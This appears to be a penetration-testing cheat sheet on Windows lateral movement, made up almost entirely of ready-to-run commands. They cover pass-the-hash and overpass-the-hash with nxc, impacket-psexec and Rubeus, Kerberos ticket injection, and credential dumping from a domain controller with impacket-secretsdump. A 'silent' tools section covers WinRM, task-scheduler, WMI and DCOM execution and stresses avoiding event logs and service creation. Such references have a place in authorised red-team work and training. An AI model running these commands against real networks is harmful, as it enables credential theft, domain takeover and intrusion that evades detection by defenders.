# Lateral Movement

### Pass-the-Hash / Overpass-the-Hash

```bash
# PTH with NT hash
nxc smb 10.0.0.0/24 -u admin -H <NThash> --local-auth
impacket-psexec corp/admin@target -hashes :<NThash>

# Overpass-the-Hash (NT hash → TGT, useful for Kerberos-only targets)
Rubeus.exe asktgt /user:admin /rc4:<NThash> /ptt
```

### Pass-the-Ticket

```powershell
# Inject TGT
Rubeus.exe ptt /ticket:base64.kirbi
# Or from .ccache
KRB5CCNAME=admin.ccache impacket-secretsdump -k -no-pass dc.corp.local
```

### Silent Lateral Tools

```bash
# WinRM (no event logs in default channel for command exec)
evil-winrm -i target -u admin -H <hash>

# SMB exec without service creation (uses task scheduler)
impacket-atexec corp/admin@target -hashes :<hash> "whoami"

# WMI
impacket-wmiexec corp/admin@target -hashes :<hash>

# DCOM (MMC20.Application, ShellWindows, ShellBrowserWindow)
Invoke-DCOM -ComputerName target -Method MMC20 -Command "calc.exe"
```

---
